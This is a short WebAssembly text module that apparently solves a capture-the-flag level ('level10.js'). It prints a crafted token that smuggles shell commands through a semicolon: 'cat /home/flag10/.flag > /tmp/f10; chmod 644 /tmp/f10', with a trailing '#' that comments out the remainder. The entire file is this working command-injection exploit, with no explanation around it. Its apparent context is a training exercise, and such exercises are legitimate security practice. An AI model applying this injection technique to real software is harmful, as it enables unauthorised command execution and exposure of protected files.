(module
  (import "wasi_snapshot_preview1" "fd_write"
    (func $fd_write (param i32 i32 i32 i32) (result i32)))
  (import "wasi_snapshot_preview1" "proc_exit"
    (func $proc_exit (param i32)))
  (memory (export "memory") 1)
  ;; token + newline written at 0x100
  ;; TOKEN (from level10.js): v1:x;cat /home/flag10/.flag > /tmp/f10;chmod 644 /tmp/f10 #126:fc60d623
  (data (i32.const 0x100)
        "v1:x;cat /home/flag10/.flag > /tmp/f10;chmod 644 /tmp/f10 #126:fc60d623\n")
  ;; iovec at 0x200: buf=0x100, len=72
  (data (i32.const 0x200) "\00\01\00\00\48\00\00\00")

  (func $_start (export "_start")
    (call $fd_write
      (i32.const 1)          ;; stdout
      (i32.const 0x200)
      (i32.const 1)
      (i32.const 0x300))
    drop
    (call $proc_exit (i32.const 0))
  )
)
